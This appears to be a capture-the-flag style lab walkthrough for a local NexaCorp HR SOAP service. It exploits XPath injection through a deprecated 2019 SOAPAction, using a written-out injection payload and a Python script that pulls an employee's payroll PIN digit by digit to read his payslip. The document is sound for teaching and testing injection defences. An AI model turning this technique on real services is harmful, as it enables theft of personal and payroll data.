# SOAP-04 · Payroll identity check: a legacy SOAPAction still routed

**Goal:** release payslip PS-E1004-2026-11 (Daniel Whitcombe, November 2026) with his per-reset payroll PIN.
**Engine:** libxml2 2.14.6 through lxml 6.2.1, XPath 1.0. **API:** SOAP, `http://127.0.0.1:8780/soap/HRDirectory`.

1. Get a token (see SOAP-01) and read the WSDL. VerifyEmployee answers `true` or `false`; the documented sample is
   E1104 with 1992-04-17:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

   ```http
   POST /soap/HRDirectory HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:hr:2023#VerifyEmployee"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:hr="urn:nexacorp:hr:2023">
     <soap:Body>
       <hr:VerifyEmployee>
         <hr:employeeId>E1104</hr:employeeId>
         <hr:dateOfBirth>1992-04-17</hr:dateOfBirth>
       </hr:VerifyEmployee>
     </soap:Body>
   </soap:Envelope>
   ```

   A quote in `dateOfBirth` is refused with a Client fault ("dateOfBirth is YYYY-MM-DD").
2. The WSDL also documents a deprecated port type for the payroll migration: the same operation with SOAPAction
   `http://hr.nexacorp.example/2019/VerifyEmployee` and the namespace `http://hr.nexacorp.example/2019/`. Send the quote
   there:

   ```http
   POST /soap/HRDirectory HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "http://hr.nexacorp.example/2019/VerifyEmployee"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:v1="http://hr.nexacorp.example/2019/">
     <soap:Body>
       <v1:VerifyEmployee>
         <v1:employeeId>E1004</v1:employeeId>
         <v1:dateOfBirth>x' or ('a'='a') and 'a'='a</v1:dateOfBirth>
       </v1:VerifyEmployee>
     </soap:Body>
   </soap:Envelope>
   ```

   `verified` is `true`; with `'a'='b'` it is `false`. The 2019 handler builds
   `boolean(/directory/employee[@id='{employeeId}' and personal/date-of-birth='{dateOfBirth}'])`.
3. Read the PIN with the index trick, one digit at a time. Inside XML text `<` must be written `&lt;`:

   ```python
   import urllib.request
   TOKEN = "…"
   ENV = ('<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:v1="http://hr.nexacorp.example/2019/">'
          '<soap:Body><v1:VerifyEmployee><v1:employeeId>E1004</v1:employeeId><v1:dateOfBirth>{}</v1:dateOfBirth>'
          '</v1:VerifyEmployee></soap:Body></soap:Envelope>')
   def oracle(cond):
       dob = f"x' or ({cond}) and 'a'='a".replace("&", "&amp;").replace("<", "&lt;")
       req = urllib.request.Request("http://127.0.0.1:8780/soap/HRDirectory", ENV.format(dob).encode(), headers={
           "Authorization": "Bearer " + TOKEN, "Content-Type": "text/xml; charset=utf-8",
           "SOAPAction": '"http://hr.nexacorp.example/2019/VerifyEmployee"'})
       return b">true</" in urllib.request.urlopen(req).read()      # <…:verified>true</…:verified>
   PIN, DIGITS = "", "0123456789"
   for n in range(1, 9):
       lo, hi = 0, 10
       while hi - lo > 1:
           mid = (lo + hi) // 2
           if oracle(f"string-length(substring-before('{DIGITS}', substring(/directory/employee[@id='E1004']/payroll/@pin,{n},1))) < {mid}"):
               hi = mid
           else:
               lo = mid
       PIN += DIGITS[lo]
   print(PIN)
   ```

4. Fetch the payslip with the PIN:

   ```http
   POST /soap/HRDirectory HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Content-Type: text/xml; charset=utf-8
   SOAPAction: "urn:nexacorp:hr:2023#GetPayslip"

   <soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:hr="urn:nexacorp:hr:2023">
     <soap:Body>
       <hr:GetPayslip>
         <hr:employeeId>E1004</hr:employeeId>
         <hr:period>2026-11</hr:period>
         <hr:payrollPin>12345678</hr:payrollPin>
       </hr:GetPayslip>
     </soap:Body>
   </soap:Envelope>
   ```

   The response is Daniel Whitcombe's payslip. The lab is solved.
5. The patched build sends the 2019 action to the validated 2023 handler: the quote is refused there too.
